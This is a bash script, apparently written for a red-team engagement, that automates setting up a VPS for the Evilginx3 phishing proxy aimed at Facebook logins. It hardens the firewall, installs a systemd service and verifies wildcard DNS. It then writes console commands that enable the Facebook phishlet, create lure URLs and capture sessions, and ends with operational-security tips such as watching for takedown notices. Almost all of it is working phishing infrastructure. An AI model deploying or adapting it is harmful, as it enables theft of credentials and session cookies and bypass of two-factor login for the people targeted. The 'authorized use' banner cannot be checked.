#!/bin/bash
# Evilginx3 Facebook Phishing - Automated VPS Setup Script
# Engagement: SOW-2026-001
# AUTHORIZED USE ONLY - Do not run without proper authorization

set -e  # Exit on error

# Color codes for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m' # No Color

# Configuration variables
PHISHING_DOMAIN="${PHISHING_DOMAIN:-}"
VPS_IP="${VPS_IP:-}"
OPERATOR_IP="${OPERATOR_IP:-}"
EVILGINX_DIR="/opt/evilginx"
GO_VERSION="1.21.5"

echo -e "${GREEN}╔════════════════════════════════════════════════════════╗${NC}"
echo -e "${GREEN}║  Evilginx3 Facebook Phishing - VPS Setup Script       ║${NC}"
echo -e "${GREEN}║  Engagement: SOW-2026-001 (0fuku.org)                 ║${NC}"
echo -e "${GREEN}║  AUTHORIZED TESTING ONLY                              ║${NC}"
echo -e "${GREEN}╚════════════════════════════════════════════════════════╝${NC}"
echo ""

# Check if running as root
if [[ $EUID -ne 0 ]]; then
   echo -e "${RED}[!] This script must be run as root${NC}" 
   exit 1
fi

# Prompt for required variables if not set
if [ -z "$PHISHING_DOMAIN" ]; then
    read -p "Enter your phishing domain (e.g., fb-security.com): " PHISHING_DOMAIN
fi

if [ -z "$VPS_IP" ]; then
    # Auto-detect public IP
    VPS_IP=$(curl -s ifconfig.me || curl -s icanhazip.com || curl -s ipinfo.io/ip)
    echo -e "${YELLOW}[*] Detected VPS IP: $VPS_IP${NC}"
    read -p "Press Enter to confirm or type a different IP: " CUSTOM_IP
    if [ ! -z "$CUSTOM_IP" ]; then
        VPS_IP=$CUSTOM_IP
    fi
fi

if [ -z "$OPERATOR_IP" ]; then
    read -p "Enter your operator IP for SSH restriction (or 'any' to skip): " OPERATOR_IP
fi

echo ""
echo -e "${GREEN}[*] Configuration:${NC}"
echo -e "    Phishing Domain: ${YELLOW}$PHISHING_DOMAIN${NC}"
echo -e "    VPS IP Address:  ${YELLOW}$VPS_IP${NC}"
echo -e "    Operator IP:     ${YELLOW}$OPERATOR_IP${NC}"
echo ""
read -p "Continue with setup? (yes/no): " CONFIRM
if [ "$CONFIRM" != "yes" ]; then
    echo -e "${RED}[!] Setup cancelled${NC}"
    exit 1
fi

echo ""
echo -e "${GREEN}[1/9] Updating system packages...${NC}"
apt update && apt upgrade -y

echo -e "${GREEN}[2/9] Installing required packages...${NC}"
apt install -y git build-essential wget curl ufw fail2ban dnsutils net-tools

echo -e "${GREEN}[3/9] Configuring firewall (UFW)...${NC}"
ufw --force reset
ufw default deny incoming
ufw default allow outgoing
ufw allow 80/tcp    comment 'HTTP - ACME challenge'
ufw allow 443/tcp   comment 'HTTPS - Phishing proxy'
ufw allow 53/udp    comment 'DNS - Evilginx nameserver'

if [ "$OPERATOR_IP" != "any" ] && [ ! -z "$OPERATOR_IP" ]; then
    echo -e "${YELLOW}[*] Restricting SSH to operator IP: $OPERATOR_IP${NC}"
    ufw allow from $OPERATOR_IP to any port 22 proto tcp comment 'SSH - Operator only'
else
    echo -e "${YELLOW}[!] WARNING: SSH is open to all IPs (not recommended)${NC}"
    ufw allow 22/tcp comment 'SSH - All IPs (INSECURE)'
fi

ufw --force enable
ufw status numbered

echo -e "${GREEN}[4/9] Installing Go ${GO_VERSION}...${NC}"
if ! command -v go &> /dev/null; then
    cd /tmp
    wget -q https://go.dev/dl/go${GO_VERSION}.linux-amd64.tar.gz
    tar -C /usr/local -xzf go${GO_VERSION}.linux-amd64.tar.gz
    echo 'export PATH=$PATH:/usr/local/go/bin' >> /root/.bashrc
    export PATH=$PATH:/usr/local/go/bin
    rm go${GO_VERSION}.linux-amd64.tar.gz
    echo -e "${GREEN}[✓] Go installed: $(go version)${NC}"
else
    echo -e "${YELLOW}[*] Go already installed: $(go version)${NC}"
fi

echo -e "${GREEN}[5/9] Creating Evilginx deployment directory...${NC}"
mkdir -p $EVILGINX_DIR
cd $EVILGINX_DIR

echo -e "${GREEN}[6/9] Downloading Evilginx3...${NC}"
# Option A: If you have the binary locally, transfer it
# Option B: Clone and build from source
echo -e "${YELLOW}[*] Please transfer your evilginx binary to: $EVILGINX_DIR/evilginx${NC}"
echo -e "${YELLOW}[*] Then copy phishlets directory to: $EVILGINX_DIR/phishlets${NC}"
echo ""
read -p "Press Enter when binary and phishlets are in place..."

if [ ! -f "$EVILGINX_DIR/evilginx" ]; then
    echo -e "${RED}[!] evilginx binary not found at $EVILGINX_DIR/evilginx${NC}"
    echo -e "${YELLOW}[*] You can transfer it with:${NC}"
    echo -e "    scp /path/to/evilginx root@$VPS_IP:$EVILGINX_DIR/"
    exit 1
fi

if [ ! -d "$EVILGINX_DIR/phishlets" ]; then
    echo -e "${RED}[!] phishlets directory not found at $EVILGINX_DIR/phishlets${NC}"
    echo -e "${YELLOW}[*] You can transfer it with:${NC}"
    echo -e "    scp -r /path/to/phishlets root@$VPS_IP:$EVILGINX_DIR/"
    exit 1
fi

chmod +x $EVILGINX_DIR/evilginx

echo -e "${GREEN}[7/9] Creating systemd service...${NC}"
cat > /etc/systemd/system/evilginx.service <<EOF
[Unit]
Description=Evilginx3 Phishing Framework
After=network.target

[Service]
Type=simple
User=root
WorkingDirectory=$EVILGINX_DIR
ExecStart=$EVILGINX_DIR/evilginx -p $EVILGINX_DIR/phishlets -c /root/.evilginx
Restart=always
RestartSec=10
StandardOutput=journal
StandardError=journal

[Install]
WantedBy=multi-user.target
EOF

systemctl daemon-reload

echo -e "${GREEN}[8/9] DNS verification...${NC}"
echo -e "${YELLOW}[*] Checking DNS resolution for $PHISHING_DOMAIN...${NC}"
RESOLVED_IP=$(dig +short $PHISHING_DOMAIN @8.8.8.8 | tail -n1)
if [ "$RESOLVED_IP" == "$VPS_IP" ]; then
    echo -e "${GREEN}[✓] DNS A record resolves correctly: $PHISHING_DOMAIN → $VPS_IP${NC}"
else
    echo -e "${RED}[!] WARNING: DNS mismatch!${NC}"
    echo -e "    Expected: $VPS_IP"
    echo -e "    Got:      $RESOLVED_IP"
    echo -e "${YELLOW}[*] Please verify your DNS records at your registrar${NC}"
fi

echo -e "${YELLOW}[*] Checking wildcard DNS...${NC}"
WILDCARD_IP=$(dig +short test.$PHISHING_DOMAIN @8.8.8.8 | tail -n1)
if [ "$WILDCARD_IP" == "$VPS_IP" ]; then
    echo -e "${GREEN}[✓] Wildcard DNS resolves correctly: *.$PHISHING_DOMAIN → $VPS_IP${NC}"
else
    echo -e "${RED}[!] WARNING: Wildcard DNS mismatch!${NC}"
    echo -e "    Expected: $VPS_IP"
    echo -e "    Got:      $WILDCARD_IP"
fi

echo ""
echo -e "${GREEN}[9/9] Creating startup configuration script...${NC}"
cat > $EVILGINX_DIR/setup_config.txt <<EOF
# Evilginx configuration commands
# Run these commands inside the Evilginx REPL on first launch

config domain $PHISHING_DOMAIN
config ipv4 external $VPS_IP
config debug false

phishlets enable facebook
phishlets hostname facebook $PHISHING_DOMAIN

lures create facebook
lures get-url 0

# Optional: Set redirect after capture
# lures edit 0 redirect_url https://www.facebook.com

# View configuration
config
phishlets
lures

# Start capturing!
# Monitor with: sessions
EOF

echo -e "${GREEN}╔════════════════════════════════════════════════════════╗${NC}"
echo -e "${GREEN}║              Setup Complete!                           ║${NC}"
echo -e "${GREEN}╚════════════════════════════════════════════════════════╝${NC}"
echo ""
echo -e "${YELLOW}Next steps:${NC}"
echo ""
echo -e "1. Start Evilginx manually for initial configuration:"
echo -e "   ${GREEN}cd $EVILGINX_DIR && ./evilginx -p ./phishlets -c ~/.evilginx${NC}"
echo ""
echo -e "2. Inside the Evilginx REPL, run the commands in:"
echo -e "   ${GREEN}cat $EVILGINX_DIR/setup_config.txt${NC}"
echo ""
echo -e "3. Or use this one-liner to paste the config:"
echo -e "   ${GREEN}cat $EVILGINX_DIR/setup_config.txt | grep -v '^#' | sed '/^\$/d'${NC}"
echo ""
echo -e "4. To run Evilginx as a service (background):"
echo -e "   ${GREEN}systemctl enable evilginx${NC}"
echo -e "   ${GREEN}systemctl start evilginx${NC}"
echo -e "   ${GREEN}journalctl -u evilginx -f${NC}  # View logs"
echo ""
echo -e "5. Access Evilginx CLI remotely:"
echo -e "   ${GREEN}ssh root@$VPS_IP${NC}"
echo -e "   ${GREEN}cd $EVILGINX_DIR && ./evilginx -cli${NC}"
echo ""
echo -e "${RED}OPERATIONAL SECURITY REMINDERS:${NC}"
echo -e "  • Use VPN/proxy when accessing this server"
echo -e "  • Monitor for takedown notices"
echo -e "  • Encrypt all captured evidence"
echo -e "  • Decommission within 7 days of engagement close"
echo ""
echo -e "${YELLOW}For troubleshooting, see: DEPLOYMENT_GUIDE_FACEBOOK.md${NC}"
echo ""
